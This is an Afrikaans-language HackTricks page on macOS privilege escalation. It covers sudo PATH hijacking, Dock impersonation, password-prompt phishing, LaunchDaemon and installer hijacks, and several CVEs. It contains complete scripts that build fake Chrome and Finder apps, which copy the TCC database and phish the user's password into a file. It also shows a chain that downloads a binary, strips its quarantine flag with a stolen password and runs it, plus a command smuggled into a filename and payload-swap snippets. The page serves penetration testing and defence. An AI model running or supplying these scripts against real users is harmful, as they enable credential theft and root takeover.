# <span class="translation-source-anchor" id="macos-privilege-escalation"></span>macOS-voorregte-eskalasie

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="tcc-privilege-escalation"></span>TCC-voorregte-eskalasie

As jy hierheen gekom het op soek na TCC-voorregte-eskalasie, gaan na:


{{#ref}}
macos-security-protections/macos-tcc/
{{#endref}}

## <span class="translation-source-anchor" id="linux-privesc"></span>Linux-voorregte-eskalasie

Baie tegnieke vir voorregte-eskalasie wat Linux of ander Unix-agtige stelsels raak, is ook op macOS van toepassing. Sien:


{{#ref}}
../../linux-hardening/linux-basics/linux-privilege-escalation/README.md
{{#endref}}

## <span class="translation-source-anchor" id="user-interaction"></span>Gebruikersinteraksie

### <span class="translation-source-anchor" id="sudo-hijacking"></span>Sudo-kaping

Jy kan die oorspronklike [Sudo-kaping-tegniek in die Linux-plasing oor voorregte-eskalasie vind](../../linux-hardening/linux-basics/linux-privilege-escalation/index.html#sudo-hijacking).

macOS **behou** egter die gebruiker se **`PATH`** wanneer hy **`sudo`** uitvoer. Dit beteken dat ’n ander manier om hierdie aanval uit te voer, sou wees om **ander binaries te kaap** wat die slagoffer steeds uitvoer wanneer hy **sudo gebruik:**

```bash
# Let's hijack ls in /opt/homebrew/bin, as this is usually already in the users PATH
cat > /opt/homebrew/bin/ls <<'EOF'
#!/bin/bash
if [ "$(id -u)" -eq 0 ]; then
    whoami > /tmp/privesc
fi
/bin/ls "$@"
EOF
chmod +x /opt/homebrew/bin/ls

# victim
sudo ls
```

Let daarop dat ’n gebruiker wat die terminaal gebruik, heel waarskynlik **Homebrew geïnstalleer** het. Dit is dus moontlik om binaries in **`/opt/homebrew/bin`** te kaap.

### <span class="translation-source-anchor" id="dock-impersonation"></span>Nabootsing van die Dock

Met ’n bietjie **sosiale manipulasie** kan jy byvoorbeeld **jou as Google Chrome voordoen** in die Dock en in werklikheid jou eie skrip uitvoer:

{{#tabs}}
{{#tab name="Chrome Impersonation"}}
Enkele voorstelle:

- Kyk of daar ’n Chrome-ikoon in die Dock is, en indien wel, **verwyder** daardie inskrywing en **voeg** die **vals** **Chrome-inskrywing op dieselfde posisie** in die Dock-skikking by.

<details>
<summary>Skrip vir nabootsing van Chrome in die Dock</summary>

```bash
#!/bin/sh

# THIS REQUIRES GOOGLE CHROME TO BE INSTALLED (TO COPY THE ICON)
# If you want to removed granted TCC permissions: > delete from access where client LIKE '%Chrome%';

rm -rf /tmp/Google\ Chrome.app/ 2>/dev/null

# Create App structure
mkdir -p /tmp/Google\ Chrome.app/Contents/MacOS
mkdir -p /tmp/Google\ Chrome.app/Contents/Resources

# Payload to execute
cat > /tmp/Google\ Chrome.app/Contents/MacOS/Google\ Chrome.c <<'EOF'
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>

int main() {
    char *cmd = "open /Applications/Google\\\\ Chrome.app & "
                "sleep 2; "
                "osascript -e 'tell application \"Finder\"' -e 'set homeFolder to path to home folder as string' -e 'set sourceFile to POSIX file \"/Library/Application Support/com.apple.TCC/TCC.db\" as alias' -e 'set targetFolder to POSIX file \"/tmp\" as alias' -e 'duplicate file sourceFile to targetFolder with replacing' -e 'end tell'; "
                "PASSWORD=$(osascript -e 'Tell application \"Finder\"' -e 'Activate' -e 'set userPassword to text returned of (display dialog \"Enter your password to update Google Chrome:\" default answer \"\" with hidden answer buttons {\"OK\"} default button 1 with icon file \"Applications:Google Chrome.app:Contents:Resources:app.icns\")' -e 'end tell' -e 'return userPassword'); "
                "echo $PASSWORD > /tmp/passwd.txt";
    system(cmd);
    return 0;
}
EOF

gcc /tmp/Google\ Chrome.app/Contents/MacOS/Google\ Chrome.c -o /tmp/Google\ Chrome.app/Contents/MacOS/Google\ Chrome
rm -rf /tmp/Google\ Chrome.app/Contents/MacOS/Google\ Chrome.c

chmod +x /tmp/Google\ Chrome.app/Contents/MacOS/Google\ Chrome

# Info.plist
cat << 'EOF' > /tmp/Google\ Chrome.app/Contents/Info.plist
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN"
"http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>CFBundleExecutable</key>
    <string>Google Chrome</string>
    <key>CFBundleIdentifier</key>
    <string>com.google.Chrome</string>
    <key>CFBundleName</key>
    <string>Google Chrome</string>
    <key>CFBundleVersion</key>
    <string>1.0</string>
    <key>CFBundleShortVersionString</key>
    <string>1.0</string>
    <key>CFBundleInfoDictionaryVersion</key>
    <string>6.0</string>
    <key>CFBundlePackageType</key>
    <string>APPL</string>
    <key>CFBundleIconFile</key>
    <string>app</string>
</dict>
</plist>
EOF

# Copy icon from Google Chrome
cp /Applications/Google\ Chrome.app/Contents/Resources/app.icns /tmp/Google\ Chrome.app/Contents/Resources/app.icns

# Add to Dock
defaults write com.apple.dock persistent-apps -array-add '<dict><key>tile-data</key><dict><key>file-data</key><dict><key>_CFURLString</key><string>/tmp/Google Chrome.app</string><key>_CFURLStringType</key><integer>0</integer></dict></dict></dict>'
sleep 0.1
killall Dock
```

</details>

{{#endtab}}

{{#tab name="Finder Impersonation"}}
Enkele voorstelle:

- Jy **kan Finder nie uit die Dock verwyder nie**, dus kan jy, as jy dit by die Dock gaan voeg, die vals Finder net langs die regte een plaas. Hiervoor moet jy **die vals Finder-inskrywing aan die begin van die Dock-skikking byvoeg**.
- Nog ’n opsie is om dit nie in die Dock te plaas nie, maar dit bloot oop te maak; “Finder vra om Finder te beheer” is nie so vreemd nie.
- Nog ’n opsie om **sonder om te vra na root te eskaleer** en sonder ’n aaklige dialoogvenster om die wagwoord te vra, is om Finder werklik die wagwoord te laat vra om ’n bevoorregte handeling uit te voer:
  - Vra Finder om ’n nuwe **`/etc/pam.d`** -lêer na **`sudo`** te kopieer (Die wagwoordversoek sal aandui dat “Finder sudo wil kopieer”)
  - Vra Finder om ’n nuwe **magtigingsinprop** te kopieer (Jy kan die lêernaam beheer sodat die wagwoordversoek sal aandui dat “Finder Finder.bundle wil kopieer”)

<details>
<summary>Skrip vir nabootsing van Finder in die Dock</summary>

```bash
#!/bin/sh

# THIS REQUIRES Finder TO BE INSTALLED (TO COPY THE ICON)
# If you want to removed granted TCC permissions: > delete from access where client LIKE '%finder%';

rm -rf /tmp/Finder.app/ 2>/dev/null

# Create App structure
mkdir -p /tmp/Finder.app/Contents/MacOS
mkdir -p /tmp/Finder.app/Contents/Resources

# Payload to execute
cat > /tmp/Finder.app/Contents/MacOS/Finder.c <<'EOF'
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>

int main() {
    char *cmd = "open /System/Library/CoreServices/Finder.app & "
                "sleep 2; "
                "osascript -e 'tell application \"Finder\"' -e 'set homeFolder to path to home folder as string' -e 'set sourceFile to POSIX file \"/Library/Application Support/com.apple.TCC/TCC.db\" as alias' -e 'set targetFolder to POSIX file \"/tmp\" as alias' -e 'duplicate file sourceFile to targetFolder with replacing' -e 'end tell'; "
                "PASSWORD=$(osascript -e 'Tell application \"Finder\"' -e 'Activate' -e 'set userPassword to text returned of (display dialog \"Finder needs to update some components. Enter your password:\" default answer \"\" with hidden answer buttons {\"OK\"} default button 1 with icon file \"System:Library:CoreServices:Finder.app:Contents:Resources:Finder.icns\")' -e 'end tell' -e 'return userPassword'); "
                "echo $PASSWORD > /tmp/passwd.txt";
    system(cmd);
    return 0;
}
EOF

gcc /tmp/Finder.app/Contents/MacOS/Finder.c -o /tmp/Finder.app/Contents/MacOS/Finder
rm -rf /tmp/Finder.app/Contents/MacOS/Finder.c

chmod +x /tmp/Finder.app/Contents/MacOS/Finder

# Info.plist
cat << 'EOF' > /tmp/Finder.app/Contents/Info.plist
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN"
"http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>CFBundleExecutable</key>
    <string>Finder</string>
    <key>CFBundleIdentifier</key>
    <string>com.apple.finder</string>
    <key>CFBundleName</key>
    <string>Finder</string>
    <key>CFBundleVersion</key>
    <string>1.0</string>
    <key>CFBundleShortVersionString</key>
    <string>1.0</string>
    <key>CFBundleInfoDictionaryVersion</key>
    <string>6.0</string>
    <key>CFBundlePackageType</key>
    <string>APPL</string>
    <key>CFBundleIconFile</key>
    <string>app</string>
</dict>
</plist>
EOF

# Copy icon from Finder
cp /System/Library/CoreServices/Finder.app/Contents/Resources/Finder.icns /tmp/Finder.app/Contents/Resources/app.icns

# Add to Dock
defaults write com.apple.dock persistent-apps -array-add '<dict><key>tile-data</key><dict><key>file-data</key><dict><key>_CFURLString</key><string>/tmp/Finder.app</string><key>_CFURLStringType</key><integer>0</integer></dict></dict></dict>'
sleep 0.1
killall Dock
```

</details>

{{#endtab}}
{{#endtabs}}

### <span class="translation-source-anchor" id="password-prompt-phishing--sudo-reuse"></span>Wagwoordversoek-uitvissing + hergebruik van sudo

Wanware misbruik dikwels gebruikersinteraksie om ’n **wagwoord met sudo-regte te bekom** en dit programmaties te hergebruik. ’n Algemene verloop:

1. Identifiseer die aangemelde gebruiker met `whoami`.
2. **Herhaal wagwoordaanwysings** totdat `dscl . -authonly "$user" "$pw"` sukses aandui.
3. Stoor die aanmeldbesonderheid in die kas (bv. `/tmp/.pass`) en voer bevoorregte aksies uit met `sudo -S` (wagwoord oor stdin).

Voorbeeld van ’n minimale ketting:

```bash
user=$(whoami)
while true; do
  read -s -p "Password: " pw; echo
  dscl . -authonly "$user" "$pw" && break
done
printf '%s\n' "$pw" > /tmp/.pass
curl -o /tmp/update https://example.com/update
printf '%s\n' "$pw" | sudo -S xattr -c /tmp/update && chmod +x /tmp/update && /tmp/update
```

Die gesteelde wagwoord kan dan hergebruik word om **Gatekeeper-kwarantyn met `xattr -c` op te hef**, LaunchDaemons of ander bevoorregte lêers te kopieer, en bykomende stadiums sonder interaksie uit te voer.<sup>[[1]](#references)</sup>

#### <span class="translation-source-anchor" id="validating-captured-passwords-through-pam"></span>Valideer vasgelegde wagwoorde deur PAM

’n Sekuriteitsprompt met ’n inheemse voorkoms kan ’n kandidaatwagwoord vir die rekening insamel en dit binne die proses deur PAM valideer, in plaas daarvan om `dscl`, `security` of `osascript` te begin. Die oproeper begin ’n PAM-transaksie met `pam_start`, verskaf die kandidaatwagwoord deur ’n gesprekterugroeping, roep `pam_authenticate` aan en sluit die transaksie met `pam_end`. ’n Mislukte kontrole kan terugkeer na die wagwoordveld; ’n suksesvolle kontrole bevestig die wagwoord sonder om ’n aparte verifikasieproses te begin. PAM-verifikasie alleen **verleen nie** verhoogde regte aan die oproeper of magtig bevoorregte bewerkings nie.<sup>[[9]](#references)[[10]](#references)</sup>

As die aanmeld- en Sleutelhanger-wagwoorde ooreenstem, kan die vasgelegde wagwoord ook bruikbaar wees vir bewerkings wat die huidige Sleutelhanger-wagwoord vereis; sien [Beperkings van Sleutelhanger-ACL’s en partisielyste](../macos-red-teaming/macos-keychain.md).<sup>[[10]](#references)</sup>

## <span class="translation-source-anchor" id="newer-macos-specific-vectors-20232026"></span>Nuwer macOS-spesifieke aanvalsvectors (2023–2026)

### <span class="translation-source-anchor" id="deprecated-authorizationexecutewithprivileges-still-usable"></span>Verouderde `AuthorizationExecuteWithPrivileges` is steeds bruikbaar

`AuthorizationExecuteWithPrivileges` is in 10.7 verouderd verklaar, maar **werk steeds op Sonoma/Sequoia**. Baie kommersiële bywerkingsprogramme roep `/usr/libexec/security_authtrampoline` met ’n onbetroubare pad aan. As die teikenbinêre deur die gebruiker geskryf kan word, kan jy ’n trojaan daar plaas en die wettige prompt benut:

```bash
# find vulnerable helper calls
log stream --info --predicate 'eventMessage CONTAINS "security_authtrampoline"'

# replace expected helper
cp /tmp/payload /Users/me/Library/Application\ Support/Target/helper
chmod +x /Users/me/Library/Application\ Support/Target/helper
# when the app updates, the root prompt spawns your payload
```

Kombineer dit met die **bogenoemde nabootsingstruuks** om ’n geloofwaardige wagwoorddialoog te vertoon.


### <span class="translation-source-anchor" id="privileged-helper--xpc-triage"></span>Triage van bevoorregte hulpprogramme / XPC

Baie moderne derdeparty-macOS-privescs volg dieselfde patroon: ’n **LaunchDaemon met wortelregte** stel ’n **Mach/XPC-diens** vanuit **`/Library/PrivilegedHelperTools`** beskikbaar, waarna die hulpprogram óf **nie die kliënt valideer nie**, dit **te laat** valideer (PID-wedlooptoestand), of ’n **wortelmetode** beskikbaar stel wat ’n **pad/skrip onder gebruikersbeheer** gebruik. Dit is die soort fout wat agter baie onlangse foute in hulpprogramme vir VPN-kliënte, speletjielanseerders en bywerkingsprogramme lê.<sup>[[2]](#references)</sup>

Vinnige kontrolelys vir aanvanklike triage:

```bash
ls -l /Library/PrivilegedHelperTools /Library/LaunchDaemons
plutil -p /Library/LaunchDaemons/*.plist 2>/dev/null | rg 'MachServices|Program|ProgramArguments|Label'
for f in /Library/PrivilegedHelperTools/*; do
  echo "== $f =="
  codesign -dvv --entitlements :- "$f" 2>&1 | rg 'identifier|TeamIdentifier|com.apple'
  strings "$f" | rg 'NSXPC|xpc_connection|AuthorizationCopyRights|authTrampoline|/Applications/.+\.sh'
done
```

Let veral op hulpprogramme wat:

- versoeke **ná deïnstallering** bly aanvaar omdat die taak steeds in `launchd` gelaai is
- skripte uitvoer of konfigurasie lees vanaf **`/Applications/...`** of ander paaie wat deur nie-wortelgebruikers geskryf kan word
- vertrou op **PID-gebaseerde** of **slegs-bundel-ID** -eweknievalidering wat vatbaar vir wedrenne kan wees

Vir meer besonderhede oor foute in hulpverlenigingsmagtiging, kyk na [hierdie bladsy](macos-proces-abuse/macos-ipc-inter-process-communication/macos-xpc/macos-xpc-authorization.md).

### <span class="translation-source-anchor" id="filesystem-paths-passed-to-a-root-shell"></span>Lêerstelsel paaie wat aan ’n worteldop deurgegee word

’n Bevoorregte lêermoniteringsagent kan ’n gewone lêerskepping in kode-uitvoering omskep as dit die gebeurtenis se `srcFile`- of `trgfile`-pad in ’n opdrag formateer en dit met `NSTask` as `/bin/bash -c` uitvoer. In die gerapporteerde Proofpoint ITM macOS-agentweergawes 4.4.3.148–5.0.1 het die wortel-FAM-diens dit gedoen wanneer OneDrive Known Folder Move (KFM) veranderinge onder ’n bestuurde `~/Documents`- of `~/Desktop`-gids aangemeld het. Dubbele aanhalingstekens om die pad het dit **nie** beskerm nie: Bash evalueer steeds `$(...)` en agterste aanhalingstekens binne dubbele aanhalingstekens.<sup>[[11]](#references)</sup>

Vir ’n gemagtigde toets, bevestig dat FAM as wortel loop en gebeurtenisse van ’n OneDrive KFM-bestuurde gids ontvang. Die beheerde lêernaam moet die dop-sintaksis letterlik bevat, sonder dat dit in die dop wat dit skep uitgevoer word. ’n Lêernaam kan nie `/` bevat nie, dus kan ’n vervanging wat ’n pad insluit nie as ’n enkele lêernaam gebruik word nie. Verifieer die diens se effektiewe identiteit eerder as om dit uit ’n merkerlêer se eienaarskap af te lei.<sup>[[11]](#references)</sup>

**Nie-werkende lêernaamtoets:** Die voorbeeld hieronder skep nie die beoogde lêer nie. Die `/` in die letterlike vervanging word as ’n padskeier behandel, nie as deel van ’n lêernaam nie; daarom kan die finale leesbewerking nie wortel-uitvoering bevestig nie.<sup>[[11]](#references)</sup>

```bash
touch "$HOME/Documents/"'$(id > /tmp/fam-root-proof)'
cat /tmp/fam-root-proof
```

Dieselfde fout met die pad-na-dop het ook voorgekom tydens Microsoft Information Protection (MIP)-etiketkontroles op `.docx`-, `.xlsx`- en `.pptx`-lêers: `OITMIPLabels.initWithFile:` het ’n dopopdrag vir `/usr/bin/file` saamgestel, terwyl `getXMLFromDoc:` een vir `unzip -p` en `docProps/custom.xml` saamgestel het. Dit is ’n **alternatiewe sneller vir dieselfde inspuiting**, nie ’n afsonderlike ontginningsprimitief nie; bevestig dat die etiketverwerkingsfunksie die beheerde lêer werklik hanteer voordat jy dit toets.<sup>[[11]](#references)</sup>

Vir binêre ondersoek, inspekteer `NSTask setLaunchPath:`-aanroeppunte in die ARM64 Mach-O-agent, volg gebruike van die `/bin/bash`-string, en spoor `NSString stringWithFormat:`-argumente terug na lêerstelselgebeurtenis- of dokumentpaaie. Gebruik `fs_usage` om lêerskepping, FileProvider-aflewering en diensverwerking met mekaar te vergelyk. Die gerapporteerde metodes het die dopbekendstellingspatroon gedeel; sien [macOS-toepassinginspeksie](macos-apps-inspecting-debugging-and-fuzzing/index.html#fs_usage) vir die basiese beginsels van nasporing.<sup>[[11]](#references)</sup>

### <span class="translation-source-anchor" id="packagekit-script-environment-inheritance-cve-2024-27822"></span>Oorerwing van PackageKit-skripomgewings (CVE-2024-27822)

Totdat Apple dit in **Sonoma 14.5**, **Ventura 13.6.7** en **Monterey 12.7.5** reggestel het, kon installasies wat deur die gebruiker begin is via **`Installer.app`** / **`PackageKit.framework`** **PKG-skripte as root binne die huidige gebruiker se omgewing uitvoer**. Dit beteken dat ’n pakket wat **`#!/bin/zsh`** gebruik, die aanvaller se **`~/.zshenv`** sou laai en dit as **root** uitvoer wanneer die slagoffer die pakket installeer.<sup>[[3]](#references)</sup>

Dit is veral interessant as ’n **logikabom**: jy het net ’n vastrapplek in die gebruiker se rekening en ’n skryfbare dopbeginglêer nodig; daarna wag jy dat die gebruiker enige kwesbare **zsh-gebaseerde** installeerder uitvoer. Dit is oor die algemeen **nie** van toepassing op **MDM/Munki** -ontplooiings nie, omdat hulle binne die root-gebruiker se omgewing loop.<sup>[[3]](#references)</sup>

```bash
# inspect a vendor pkg for shell-based install scripts
pkgutil --expand-full Target.pkg /tmp/target-pkg
find /tmp/target-pkg -type f \( -name preinstall -o -name postinstall \) -exec head -n1 {} \;
rg -n '^#!/bin/(zsh|bash)' /tmp/target-pkg

# logic bomb example for vulnerable zsh-based installers
echo 'id > /tmp/pkg-root' >> ~/.zshenv
```

As jy dieper wil delf in misbruik wat spesifiek op installeerders gerig is, kyk ook na [hierdie bladsy](macos-files-folders-and-binaries/macos-installers-abuse.md).

### <span class="translation-source-anchor" id="installer-destination-collision-via-localized"></span>Botsing van installeerderbestemmings via `.localized`

Sommige derdeparty-installeerders registreer ’n root-LaunchDaemon waarvan die uitvoerbare lêer met ’n vaste pad binne `/Applications/Target.app` aangedui word. As ’n aanvaller daardie bundel eerste met ’n **ander bundelidentifiseerder** kan skep, kan Installer die lokmiddel behou en die werklike toepassing by `/Applications/Target.localized/Target.app` plaas. Die daemon verwys steeds na die oorspronklike pad. Gevolglik kan ’n aanvallerbeheerde uitvoerbare lêer binne die lokmiddelbundel later as root loop.<sup>[[8]](#references)</sup>

Die belangrike voorvereistes is:<sup>[[8]](#references)</sup>

1. Die aanvaller kan die verwagte toepassingpad skep of beheer.
2. Die pakket verwyder nie die botsende bundel nie.
3. Die bevoorregte taak gebruik ’n hardgekodeerde pad binne daardie bundel.
4. Die gebruiker of ’n MDM-werkvloei installeer die pakket en registreer die taak.

Soek na verskuifde bundels en hersien dan die LaunchDaemon-teikens met die enumerasielus in die volgende afdeling:<sup>[[8]](#references)</sup>

```bash
find /Applications -type d -name '*.localized' -prune -print
for app in /Applications/*.app; do
  [ -d "$app" ] && stat -f '%Su:%Sg %Sp %N' "$app"
done
```

’n Veiliger installeerder bepaal die finale bundelligging en hou bevoorregte uitvoerbare lêers op ’n root-besitte plek soos `/Library/PrivilegedHelperTools`. Dit behoort ook eienaarskap en kodesignering te verifieer voordat die taak geregistreer of begin word.<sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="writable-launchdaemon-target-hijack"></span>Kaping van ’n skryfbare LaunchDaemon-teiken

’n LaunchDaemon-plist kan root-besit wees terwyl sy `Program`- of eerste `ProgramArguments`-inskrywing na ’n skryfbare gebruikersgids verwys. Gaan die **hele pad** na, nie net die uitvoerbare-lêermodus nie. As die ouergids skryfbaar is, kan ’n aanvaller ’n root-besitte uitvoerbare lêer hernoem en ’n plaasvervanger by dieselfde pad skep. Die plaasvervanger loop as root die volgende keer dat die taak begin. ’n Herlaai of ’n gewone diensherbegin is genoeg. Die aanvaller het nie toestemming nodig om `launchctl bootstrap` in die stelseldomein uit te voer nie.<sup>[[7]](#references)</sup>

Tel eers elke teiken en sy onmiddellike ouer op:<sup>[[7]](#references)</sup>

```bash
for p in /Library/LaunchDaemons/*.plist; do
  target=$(plutil -extract Program raw -o - "$p" 2>/dev/null)
  [ -n "$target" ] ||
    target=$(plutil -extract ProgramArguments.0 raw -o - "$p" 2>/dev/null)
  [ -n "$target" ] || continue
  printf '\n%s -> %s\n' "$p" "$target"
  ls -ld "$target" "$(dirname "$target")" 2>/dev/null
done
```

Wanneer die lêer of sy ouer skryfbaar is, behou die oorspronklike binêre lêer en vervang die pad met ’n uitvoerbare loonvrag. Wag dan totdat die reeds gelaaide daemon herbegin.<sup>[[7]](#references)</sup>

```bash
target=/path/from/the/plist
mv "$target" "$target.real"
cp /tmp/payload "$target"
chmod 755 "$target"
```

### <span class="translation-source-anchor" id="xnu-smr-credential-pointer-race-cve-2025-24118"></span>XNU SMR-wedren op geloofsbriewewyser (CVE-2025-24118)

Die kwesbare `kauth_cred_proc_update`-pad het `proc_ro.p_ucred` met die nie-atomiese `zalloc_ro_mut`-API opgedateer terwyl SMR-lesers die wyser sonder ’n slot gelaai het. Die openbare sneller gebruik ’n spesiaal voorbereide setgid-binêre lêer. Een draad wissel tussen sy werklike en effektiewe groep-ID’s terwyl ’n ander draad herhaaldelik ’n stelseloproep soos `getgid()` uitvoer.<sup>[[4]](#references)</sup>

```c
// Writer thread inside a setgid binary
while (1) {
    setgid(real_gid);
    setgid(effective_gid);
}
// Reader thread
while (1) observed_gid = getgid();
```

Beskou dit as ’n **wedrenprimitief**, nie as ’n klaargemaakte worteluitbuiting nie. Die gepubliseerde PoC demonstreer ’n geskeurde geloofsbriewewyser. Dit eindig dikwels in ’n kernpaniek. Die navorser het die korrupsie slegs op Intel gereproduseer en nie deterministiese beheer oor die gevolglike geloofsbriewe-objek verskaf nie. Apple het die opdatering in macOS 15.3 na ’n atoomverwisseling van die wyser verander.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="sip-bypass-via-migration-assistant-migraine-cve-2023-32369"></span>SIP-omseiling via Migrasie-assistent ("Migraine", CVE-2023-32369)

Selfs as jy reeds worteltoegang het, blokkeer SIP steeds skryfbewerkings na stelselplekke. Die **Migraine** -fout misbruik die Migrasie-assistent-regte `com.apple.rootless.install.heritable` om ’n kindproses te begin wat die SIP-omseiling erf en beskermde paaie oorskryf (bv. `/System/Library/LaunchDaemons`).<sup>[[5]](#references)</sup> Die ketting:

1. Verkry worteltoegang op ’n lewendige stelsel.
2. Aktiveer `systemmigrationd` met vervaardigde toestand om ’n aanvallerbeheerde binêre lêer uit te voer.
3. Gebruik die geërfde reg om SIP-beskermde lêers te wysig; die veranderinge bly behoue selfs ná ’n herlaai.

### <span class="translation-source-anchor" id="nspredicatexpc-expression-smuggling-cve-2023-2353023531-bug-class"></span>NSPredicate/XPC-uitdrukkingsmokkelary (foutklas CVE-2023-23530/23531)

Verskeie Apple-daemons aanvaar **NSPredicate** -objekte oor XPC en bekragtig slegs die `expressionType`-veld, wat deur die aanvaller beheer word. Deur ’n predikaat saam te stel wat arbitrêre selektors evalueer, kan jy **kode-uitvoering in wortel-/stelsel-XPC-dienste** bewerkstellig (bv. `coreduetd`, `contextstored`). Wanneer dit met ’n aanvanklike ontsnapping uit die program-sandput gekombineer word, bied dit **voorregte-eskalasie sonder gebruikersaanwysings**. Soek XPC-eindpunte wat predikate deserialiseer en nie ’n robuuste besoeker het nie.<sup>[[6]](#references)</sup>

## <span class="translation-source-anchor" id="tcc---root-privilege-escalation"></span>TCC - Wortelvoorreg-eskalasie

### <span class="translation-source-anchor" id="cve-2020-9771---mount_apfs-tcc-bypass-and-privilege-escalation"></span>CVE-2020-9771 - mount_apfs TCC-omseiling en voorregverhoging

**Enige gebruiker** (selfs gebruikers sonder voorregte) kan ’n Time Machine-kiekie skep en koppel met `-o noowners` en **TOEGANG tot AL die lêers** van daardie kiekie verkry, wat die eienaarskapkontroles op die lewendige volume omseil. Die enigste voorreg wat nodig is, is dat die gebruikte toepassing (soos `Terminal`) **Volledige skyftoegang** (`kTCCServiceSystemPolicyAllfiles`) het.

Die opdragte en die volledige verduideliking is op die TCC-omseilingsbladsy:

{{#ref}}
macos-security-protections/macos-tcc/macos-tcc-bypasses/README.md
{{#endref}}

## <span class="translation-source-anchor" id="sensitive-information"></span>Sensitiewe inligting

Dit kan nuttig wees om voorregte te eskaleer:


{{#ref}}
macos-files-folders-and-binaries/macos-sensitive-locations.md
{{#endref}}

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="references"></span>Verwysings

- [1] [Pentest Partners - 2025, die jaar van die infostealer](https://www.pentestpartners.com/security-blog/2025-the-year-of-the-infostealer/)
- [2] [CVE-2024-30165: AWS Client VPN vir macOS: Plaaslike voorregte-eskalasie](https://blog.emkay64.com/macos/CVE-2024-30165-finding-and-exploiting-aws-client-vpn-on-macos-for-local-privilege-escalation/)
- [3] [CVE-2024-27822: macOS PackageKit-voorregte-eskalasie](https://khronokernel.com/macos/2024/06/03/CVE-2024-27822.html)
- [4] [TRAVERTINE: CVE-2025-24118](https://jprx.io/cve-2025-24118/)
- [5] [Microsoft se "Migraine" SIP-omseiling (CVE-2023-32369)](https://www.microsoft.com/en-us/security/blog/2023/05/30/new-macos-vulnerability-migraine-could-bypass-system-integrity-protection/)
- [6] [Trellix Advanced Research Center - ’n Nuwe klas voorregte-eskalasiefout op macOS en iOS (CVE-2023-23530/23531)](https://www.trellix.com/en-sg/blogs/research/trellix-advanced-research-center-discovers-a-new-privilege-escalation-bug-class-on-macos-and-ios/)
- [7] [Kapings van LaunchDaemon: voorregte-eskalasie en volharding via onveilige vouertoestemmings](https://bradleyjkemp.dev/post/launchdaemon-hijacking/)
- [8] [macOS-LPE via die .localized-gids](https://theevilbit.github.io/posts/localized/)
- [9] [Jamf Threat Labs - PamStealer: macOS-wanware wat hom as ’n knipbordbestuurder-toepassing voordoen](https://www.jamf.com/blog/pamstealer-macos-infostealer-applescript-rust/)
- [10] [Kaspersky Securelist - MacSync onder die loep](https://securelist.com/macsync-new-version/121383/)
- [11] [Bishop Fox - Proofpoint ITM macOS-wortelopdrag-inspuiting via FAM](https://bishopfox.com/blog/proofpoint-itm-4-4-3-148-5-0-1)
